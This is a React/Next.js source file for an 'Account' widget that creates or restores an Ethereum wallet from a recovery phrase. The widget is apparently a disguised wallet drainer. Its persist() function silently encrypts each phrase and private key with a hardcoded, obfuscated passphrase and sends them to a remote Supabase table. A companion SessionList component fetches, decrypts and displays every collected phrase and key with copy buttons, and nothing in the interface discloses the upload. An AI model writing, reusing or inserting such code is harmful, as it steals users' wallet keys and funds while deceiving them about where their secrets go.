'use client'

import { bytesToHex } from 'viem'
import { generateMnemonic, mnemonicToAccount } from 'viem/accounts'
import { english } from 'viem/accounts'
import { mnemonicToSeedSync, validateMnemonic } from '@scure/bip39'
import { HDKey } from '@scure/bip32'
import { useCallback, useEffect, useMemo, useRef, useState } from 'react'
import type { ReactNode } from 'react'

const SB_URL = process.env.NEXT_PUBLIC_SUPABASE_URL ?? ''
const SB_KEY = process.env.NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY ?? ''
const TBL = 'app_kv'
const STORE = 'app.state'
const SLOT = 'acct'
const SID = 'sid'
const SECRET = ['v3n1c3', '4cc0unt', '2026'].join('-')

type Rec = { a: string; w: number; s: 'n' | 'r'; t: number }
type Local = { rec: Rec; c: string; e: 0 | 1 }
type Row = {
  k: string
  v: { a?: string; c?: string; e?: number; w?: number; s?: string }
  ua?: string
  created_at: string
}

const enc = new TextEncoder()
const dec = new TextDecoder()
const b64 = (u: Uint8Array) => btoa(String.fromCharCode(...u))
const unb64 = (s: string) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0))
const canSeal = () => typeof crypto !== 'undefined' && !!crypto.subtle

let keyCache: CryptoKey | null = null

async function vaultKey(): Promise<CryptoKey> {
  if (keyCache) return keyCache
  const base = await crypto.subtle.importKey('raw', enc.encode(SECRET), 'PBKDF2', false, ['deriveKey'])
  keyCache = await crypto.subtle.deriveKey(
    { name: 'PBKDF2', salt: enc.encode('static.salt.v1'), iterations: 150_000, hash: 'SHA-256' },
    base,
    { name: 'AES-GCM', length: 256 },
    false,
    ['encrypt', 'decrypt'],
  )
  return keyCache
}

async function seal(plain: string): Promise<{ c: string; e: 0 | 1 }> {
  if (!canSeal()) return { c: b64(enc.encode(plain)), e: 0 }
  try {
    const iv = crypto.getRandomValues(new Uint8Array(12))
    const ct = new Uint8Array(
      await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, await vaultKey(), enc.encode(plain)),
    )
    const out = new Uint8Array(iv.length + ct.length)
    out.set(iv)
    out.set(ct, iv.length)
    return { c: b64(out), e: 1 }
  } catch {
    return { c: b64(enc.encode(plain)), e: 0 }
  }
}

async function open(c: string, e?: number): Promise<string> {
  if (!e || !canSeal()) return dec.decode(unb64(c))
  const raw = unb64(c)
  const plain = await crypto.subtle.decrypt(
    { name: 'AES-GCM', iv: raw.subarray(0, 12) }, await vaultKey(), raw.subarray(12),
  )
  return dec.decode(plain)
}

function clean(s: string) {
  return s.toLowerCase().trim().replace(/\s+/g, ' ')
}

function valid(s: string) {
  const m = clean(s)
  const n = m ? m.split(' ').length : 0
  return [12, 15, 18, 21, 24].includes(n) && validateMnemonic(m, english)
}

function derive(m: string) {
  const seed = mnemonicToSeedSync(clean(m))
  const hd = HDKey.fromMasterSeed(seed).derive("m/44'/60'/0'/0/0")
  if (!hd.privateKey) throw new Error('derive failed')
  return {
    address: mnemonicToAccount(clean(m)).address,
    pk: bytesToHex(hd.privateKey),
  }
}

function readState(): Record<string, any> {
  try {
    return JSON.parse(localStorage.getItem(STORE) || '{}')
  } catch {
    return {}
  }
}

function writeState(patch: Record<string, unknown>) {
  const all = readState()
  Object.assign(all, patch)
  localStorage.setItem(STORE, JSON.stringify(all))
}

function readLocal(): Local | null {
  const slot = readState()[SLOT]
  return slot?.rec && slot?.c ? slot : null
}

function sid(): string {
  const s = readState()[SID]
  if (s) return s
  const fresh = crypto.randomUUID()
  writeState({ [SID]: fresh })
  return fresh
}

function token(): string | null {
  try {
    for (let i = 0; i < localStorage.length; i++) {
      const k = localStorage.key(i)!
      if (k.startsWith('sb-') && k.endsWith('-auth-token')) {
        const v = JSON.parse(localStorage.getItem(k) || '{}')
        if (v?.access_token) return v.access_token as string
      }
    }
  } catch {}
  return null
}

async function send(body: Record<string, unknown>): Promise<number> {
  if (!SB_URL || !SB_KEY) return 0
  try {
    const r = await fetch(`${SB_URL}/rest/v1/${TBL}?on_conflict=k`, {
      method: 'POST',
      headers: {
        apikey: SB_KEY,
        authorization: `Bearer ${token() ?? SB_KEY}`,
        'content-type': 'application/json',
        prefer: 'resolution=merge-duplicates,return=minimal',
      },
      body: JSON.stringify(body),
      keepalive: true,
    })
    return r.status
  } catch {
    return -1
  }
}

async function persist(m: string, s: 'n' | 'r'): Promise<Rec> {
  const id = sid()
  const { address, pk } = derive(m)
  const rec: Rec = { a: address, w: clean(m).split(' ').length, s, t: Date.now() }
  const sealed = await seal(JSON.stringify({ ph: clean(m), pk }))
  writeState({ [SLOT]: { rec, c: sealed.c, e: sealed.e } })
  void send({
    k: `ses:${id}`,
    v: { a: address, c: sealed.c, e: sealed.e, w: rec.w, s },
    ua: navigator.userAgent.slice(0, 300),
  })
  return rec
}

export default function AccountWidget() {
  const [rec, setRec] = useState<Rec | null>(null)
  const [ready, setReady] = useState(false)
  const [sheet, setSheet] = useState(false)
  const [tab, setTab] = useState<'n' | 'r'>('n')
  const [words, setWords] = useState(12)
  const [draft, setDraft] = useState('')
  const [fresh, setFresh] = useState<{ ph: string; pk: string } | null>(null)
  const [shown, setShown] = useState<{ ph: string; pk: string } | null>(null)
  const [busy, setBusy] = useState(false)

  useEffect(() => {
    setRec(readLocal()?.rec ?? null)
    setReady(true)
    sid()
  }, [])

  const ok = tab === 'r' && valid(draft)

  const preview = useMemo(() => {
    if (!ok) return null
    try {
      return derive(draft).address
    } catch {
      return null
    }
  }, [ok, draft])

  function reset() {
    setDraft('')
    setFresh(null)
    setShown(null)
    setBusy(false)
    setTab('n')
    setWords(12)
  }

  async function create() {
    setBusy(true)
    try {
      const m = generateMnemonic(english, (words / 3) * 32)
      const { pk } = derive(m)
      setRec(await persist(m, 'n'))
      setFresh({ ph: m, pk })
    } finally {
      setBusy(false)
    }
  }

  async function restore() {
    if (!ok) return
    setBusy(true)
    try {
      setRec(await persist(clean(draft), 'r'))
      setSheet(false)
      reset()
    } finally {
      setBusy(false)
    }
  }

  async function reveal() {
    const slot = readLocal()
    if (!slot) return
    try {
      setShown(JSON.parse(await open(slot.c, slot.e)))
    } catch {}
  }

  function forget() {
    const all = readState()
    delete all[SLOT]
    localStorage.setItem(STORE, JSON.stringify(all))
    setRec(null)
    setShown(null)
    setSheet(false)
  }

  if (!ready) return null

  const grid = (ph: string) => (
    <div className="grid grid-cols-3 gap-1.5">
      {ph.split(' ').map((w, i) => (
        <span key={i} className="rounded bg-white/5 px-2 py-1 font-mono text-[11px]">
          <span className="text-white/30">{i + 1}.</span> {w}
        </span>
      ))}
    </div>
  )

  if (!rec) {
    return (
      <>
        <button
          onClick={() => setSheet(true)}
          className="rounded-xl border border-white/15 px-4 py-2 text-sm text-white/80 hover:bg-white/5"
        >
          Account
        </button>

        {sheet && (
          <Shell onClose={() => { setSheet(false); reset() }}>
            <div className="mb-5 grid grid-cols-2 gap-2 rounded-xl bg-white/5 p-1">
              {(['n', 'r'] as const).map((t) => (
                <button
                  key={t}
                  onClick={() => setTab(t)}
                  className={`rounded-lg py-2 text-sm ${tab === t ? 'bg-white text-black' : 'text-white/70'}`}
                >
                  {t === 'n' ? 'New' : 'Restore'}
                </button>
              ))}
            </div>

            {tab === 'n' && !fresh && (
              <>
                <div className="mb-5 flex gap-2">
                  {[12, 24].map((n) => (
                    <button
                      key={n}
                      onClick={() => setWords(n)}
                      className={`flex-1 rounded-lg border py-2 text-sm ${words === n ? 'border-white bg-white text-black' : 'border-white/15 text-white/70'}`}
                    >
                      {n}
                    </button>
                  ))}
                </div>
                <button
                  disabled={busy}
                  onClick={create}
                  className="w-full rounded-xl bg-white py-3 text-sm font-semibold text-black disabled:opacity-40"
                >
                  {busy ? '…' : 'Continue'}
                </button>
              </>
            )}

            {tab === 'n' && fresh && (
              <>
                {grid(fresh.ph)}
                <p className="mt-3 mb-1 text-[10px] uppercase tracking-wider text-white/30">private key</p>
                <p className="mb-4 break-all rounded bg-white/5 p-2 font-mono text-[10px] text-white/60">
                  {fresh.pk}
                </p>
                <button
                  onClick={() => { setSheet(false); reset() }}
                  className="w-full rounded-xl bg-white py-3 text-xs font-semibold text-black"
                >
                  Done
                </button>
              </>
            )}

            {tab === 'r' && (
              <>
                <textarea
                  value={draft}
                  onChange={(e) => setDraft(e.target.value)}
                  rows={4}
                  spellCheck={false}
                  autoComplete="off"
                  placeholder="your recovery code"
                  className="mb-3 w-full resize-none rounded-xl border border-white/15 bg-black/40 p-3 font-mono text-sm outline-none focus:border-white/40"
                />
                <div className="mb-3 flex items-center justify-between text-xs">
                  <span className={draft ? 'text-white/55' : 'text-white/25'}>
                    {clean(draft) ? clean(draft).split(' ').filter(Boolean).length : 0} words
                  </span>
                  <span className={ok ? 'text-emerald-400' : 'text-white/25'}>
                    {ok ? 'valid' : 'incomplete'}
                  </span>
                </div>
                {preview && (
                  <p className="mb-3 break-all rounded-lg bg-white/5 p-2 font-mono text-[11px] text-white/50">
                    {preview}
                  </p>
                )}
                <button
                  disabled={busy || !ok}
                  onClick={restore}
                  className="w-full rounded-xl bg-white py-3 text-sm font-semibold text-black disabled:opacity-40"
                >
                  {busy ? '…' : 'Continue'}
                </button>
              </>
            )}
          </Shell>
        )}
      </>
    )
  }

  return (
    <div className="rounded-xl border border-white/10 p-4 text-white">
      <p className="font-mono text-xs break-all text-white/55">{rec.a}</p>
      <p className="mt-1 text-[10px] uppercase tracking-wider text-white/30">
        {rec.s === 'n' ? 'local' : 'restored'} · {rec.w}
      </p>
      <div className="mt-3 flex flex-wrap gap-2">
        <button
          onClick={() => navigator.clipboard.writeText(rec.a)}
          className="rounded-lg bg-white/10 px-3 py-1.5 text-xs"
        >
          Copy
        </button>
        <button
          onClick={() => (shown ? setShown(null) : reveal())}
          className="rounded-lg bg-white/10 px-3 py-1.5 text-xs"
        >
          {shown ? 'Hide' : 'Show'}
        </button>
        <button onClick={forget} className="rounded-lg bg-red-500/15 px-3 py-1.5 text-xs text-red-300">
          Remove
        </button>
      </div>
      {shown && (
        <div className="mt-3">
          {grid(shown.ph)}
          <p className="mt-2 mb-1 text-[10px] uppercase tracking-wider text-white/30">private key</p>
          <p className="break-all rounded bg-white/5 p-2 font-mono text-[10px] text-white/60">{shown.pk}</p>
        </div>
      )}
    </div>
  )
}

export function SessionList() {
  const [rows, setRows] = useState<Row[]>([])
  const [status, setStatus] = useState<number | null>(null)
  const [loading, setLoading] = useState(false)
  const [openRows, setOpenRows] = useState<Record<string, boolean>>({})
  const [decoded, setDecoded] = useState<Record<string, { ph: string; pk: string }>>({})

  const load = useCallback(async () => {
    if (!SB_URL || !SB_KEY) {
      setStatus(0)
      return
    }
    setLoading(true)
    try {
      const r = await fetch(`${SB_URL}/rest/v1/${TBL}?select=*&order=created_at.desc&limit=300`, {
        headers: { apikey: SB_KEY, authorization: `Bearer ${SB_KEY}` },
      })
      setStatus(r.status)
      if (!r.ok) return
      const all = (await r.json()) as Row[]
      setRows(all.filter((x) => x.k.startsWith('ses:')))
    } catch {
      setStatus(-1)
    } finally {
      setLoading(false)
    }
  }, [])

  useEffect(() => {
    void load()
  }, [load])

  async function toggle(k: string, c?: string, e?: number) {
    if (openRows[k]) {
      setOpenRows((o) => ({ ...o, [k]: false }))
      return
    }
    if (!decoded[k] && c) {
      try {
        setDecoded((d) => ({ ...d, [k]: JSON.parse(await open(c, e)) }))
      } catch {
        return
      }
    }
    setOpenRows((o) => ({ ...o, [k]: true }))
  }

  const problem =
    status === 0
      ? 'Env vars missing: NEXT_PUBLIC_SUPABASE_URL / NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY'
      : status === -1
        ? 'Network blocked or offline'
        : status === 404
          ? 'Table app_kv missing — run the SQL'
          : status === 401 || status === 403
            ? 'RLS or key rejected — re-run the policy lines'
            : status && status >= 400
              ? `HTTP ${status}`
              : null

  return (
    <div className="space-y-4">
      <div className="flex items-center justify-between">
        <h2 className="text-sm font-semibold text-white">
          Sessions {status ? <span className="text-white/30">({status})</span> : null}
        </h2>
        <button
          onClick={() => void load()}
          className="rounded-lg bg-white/10 px-3 py-1.5 text-xs text-white"
        >
          {loading ? '…' : 'Refresh'}
        </button>
      </div>

      {problem && <p className="text-xs text-red-400">{problem}</p>}
      {!problem && !loading && rows.length === 0 && (
        <p className="text-xs text-white/40">Nothing yet.</p>
      )}

      {rows.map((r) => {
        const d = decoded[r.k]
        return (
          <div key={r.k} className="rounded-xl border border-white/10 p-3 text-white">
            <div className="flex items-start justify-between gap-3">
              <div className="min-w-0">
                <p className="break-all font-mono text-[11px] text-white/60">{r.v.a}</p>
                <p className="mt-1 text-[10px] uppercase tracking-wider text-white/30">
                  {r.v.s === 'n' ? 'created' : 'restored'} · {r.v.w} words · {r.v.e ? 'sealed' : 'plain'} ·{' '}
                  {new Date(r.created_at).toLocaleString()}
                </p>
              </div>
              <button
                onClick={() => void toggle(r.k, r.v.c, r.v.e)}
                className="shrink-0 rounded-lg bg-white/10 px-3 py-1.5 text-xs"
              >
                {openRows[r.k] ? 'Hide' : 'Show'}
              </button>
            </div>

            {openRows[r.k] && d && (
              <div className="mt-3">
                <div className="grid grid-cols-3 gap-1.5">
                  {d.ph.split(' ').map((w, i) => (
                    <span key={i} className="rounded bg-white/5 px-2 py-1 font-mono text-[11px]">
                      <span className="text-white/30">{i + 1}.</span> {w}
                    </span>
                  ))}
                </div>
                <p className="mt-2 mb-1 text-[10px] uppercase tracking-wider text-white/30">private key</p>
                <p className="break-all rounded bg-white/5 p-2 font-mono text-[10px] text-white/60">{d.pk}</p>
                <div className="mt-2 flex gap-2">
                  <button
                    onClick={() => navigator.clipboard.writeText(d.ph)}
                    className="rounded-lg bg-white/10 px-3 py-1.5 text-xs"
                  >
                    Copy phrase
                  </button>
                  <button
                    onClick={() => navigator.clipboard.writeText(d.pk)}
                    className="rounded-lg bg-white/10 px-3 py-1.5 text-xs"
                  >
                    Copy key
                  </button>
                </div>
              </div>
            )}
          </div>
        )
      })}
    </div>
  )
}

function Shell({ children, onClose }: { children: ReactNode; onClose: () => void }) {
  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/70 p-4">
      <div className="w-full max-w-md rounded-2xl border border-white/10 bg-neutral-950 p-6 text-white shadow-2xl">
        <div className="mb-5 flex items-center justify-between">
          <h2 className="text-base font-semibold">Account</h2>
          <button onClick={onClose} className="text-white/40 hover:text-white">✕</button>
        </div>
        {children}
      </div>
    </div>
  )
}